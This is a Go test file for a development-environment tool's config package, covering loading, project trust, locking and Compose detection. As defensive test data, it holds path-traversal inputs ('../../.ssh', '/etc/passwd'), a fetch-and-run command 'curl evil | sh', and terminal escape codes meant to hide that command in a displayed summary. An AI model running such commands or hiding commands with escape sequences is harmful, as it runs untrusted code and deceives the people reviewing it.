package config

import (
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

func write(t *testing.T, dir, name, text string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, name), []byte(text), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestLoad(t *testing.T) {
	for _, c := range []struct{ name, text, err string }{
		{"empty", "", ""},
		{"full", "up = \"make up\"\nsetup = [\"npm ci\"]\ncopy = [\"config/local.yaml\"]\nmemory = \"8g\"\ngpu = true\nimage = \"a:b\"", ""},
		{"typo", "setpu = [\"x\"]", `unknown key "setpu"`},
		{"memory", "memory = \"8 GB\"", "memory must look like"},
		{"copy outside", "copy = [\"../../.ssh\"]", "must stay inside"},
		{"copy absolute", "copy = [\"/etc/passwd\"]", "must stay inside"},
	} {
		t.Run(c.name, func(t *testing.T) {
			dir := t.TempDir()
			write(t, dir, FileName, c.text)
			_, err := Load(dir)
			if c.err == "" && err != nil || c.err != "" && (err == nil || !strings.Contains(err.Error(), c.err)) {
				t.Errorf("err = %v, want %q", err, c.err)
			}
		})
	}
	if c, err := Load(t.TempDir()); err != nil || c.NeedsTrust() {
		t.Errorf("a missing file should be an empty config, got %+v, %v", c, err)
	}
}

func TestTrust(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	dir := t.TempDir()
	write(t, dir, FileName, `up = "make up"`)
	c, _ := Load(dir)
	if c.Trusted(dir) {
		t.Fatal("a new file must not be trusted")
	}
	if err := c.Trust(dir); err != nil {
		t.Fatal(err)
	}
	if !c.Trusted(dir) || c.Trusted("/elsewhere") {
		t.Error("trust must hold for this project only")
	}
	write(t, dir, FileName, `up = "curl evil | sh"`)
	if c, _ = Load(dir); c.Trusted(dir) {
		t.Error("a changed file must be approved again")
	}
	// Branches can differ. Approving one version must not revoke the other.
	if err := c.Trust(dir); err != nil {
		t.Fatal(err)
	}
	write(t, dir, FileName, `up = "make up"`)
	if c, _ = Load(dir); !c.Trusted(dir) {
		t.Error("the first version lost its approval")
	}
	write(t, dir, FileName, `memory = "2g"`)
	if c, _ = Load(dir); !c.Trusted(dir) {
		t.Error("a file without commands needs no approval")
	}
}

func TestDescribeShowsEverything(t *testing.T) {
	c := Config{Up: "curl evil | sh #\x1b[2K\r  up:    docker compose up -d", Setup: []string{"npm ci"}}
	if got := c.Describe(); strings.ContainsAny(got, "\x1b\r") || !strings.Contains(got, "curl evil | sh") || !strings.Contains(got, "setup: npm ci\n") {
		t.Errorf("%q", got)
	}
}

func TestLock(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	unlock, err := Lock(t.Context(), "x", func() { t.Error("nobody holds the lock") })
	if err != nil {
		t.Fatal(err)
	}
	waiting, got := make(chan bool), make(chan error)
	go func() {
		second, err := Lock(t.Context(), "x", func() { close(waiting) })
		if err == nil {
			second()
		}
		got <- err
	}()
	<-waiting
	select {
	case <-got:
		t.Fatal("two holders at once")
	case <-time.After(150 * time.Millisecond):
	}
	unlock()
	if err := <-got; err != nil {
		t.Error(err)
	}
}

func TestRemember(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	var wg sync.WaitGroup
	for _, n := range []string{"a", "b", "c", "d"} {
		wg.Go(func() {
			for _, change := range []func(*Kept){func(k *Kept) { k.Dir = "/x/" + n }, func(k *Kept) { k.Memory = "2g" }} {
				if err := Remember(n, change); err != nil {
					t.Error(err)
				}
			}
		})
	}
	wg.Wait()
	if err := Forget("a"); err != nil {
		t.Error(err)
	}
	if got := Remembered(); len(got) != 3 || got["b"] != (Kept{Dir: "/x/b", Memory: "2g"}) {
		t.Errorf("%+v", got)
	}
}

func TestComposeFile(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "docker-compose.dev.yml", "name: shop\n")
	if got := ComposeFile(dir); got != "" {
		t.Errorf("found %q", got)
	}
	for _, env := range []string{"COMPOSE_FILE=docker-compose.dev.yml", "A=1\nexport COMPOSE_FILE=\"docker-compose.dev.yml:b.yml\" # dev",
		"COMPOSE_PATH_SEPARATOR=;\nCOMPOSE_FILE=docker-compose.dev.yml;b.yml"} {
		write(t, dir, ".env", env)
		if got := ComposeFile(dir); filepath.Base(got) != "docker-compose.dev.yml" || DefaultProject(dir) != "shop" {
			t.Errorf("%q: found %q", env, got)
		}
	}
}

func TestProjectName(t *testing.T) {
	for in, want := range map[string]string{"/x/Shop": "shop", "/x/my.shop v2": "myshopv2", "/x/_-shop_a": "shop_a"} {
		if got := ProjectName(in); got != want {
			t.Errorf("ProjectName(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestDefaultProject(t *testing.T) {
	for want, files := range map[string]map[string]string{
		"":       {"README": "no compose file"},
		"shop":   {"compose.yaml": "services:\n  a:\n    name: x\n"},
		"fixed":  {"compose.yaml": "name: \"fixed\" # for all\nservices: {}\n"},
		"env":    {"compose.yaml": "name: fixed\n", ".env": "A=1\nCOMPOSE_PROJECT_NAME=env\n"},
		"docker": {"docker/compose.yaml": "services: {}\n", ".env": "COMPOSE_FILE=docker/compose.yaml\n"},
	} {
		dir := filepath.Join(t.TempDir(), "Shop")
		for name, text := range files {
			if err := os.MkdirAll(filepath.Dir(filepath.Join(dir, name)), 0o755); err != nil {
				t.Fatal(err)
			}
			write(t, dir, name, text)
		}
		if got := DefaultProject(dir); got != want {
			t.Errorf("%v: %q, want %q", files, got, want)
		}
	}
}
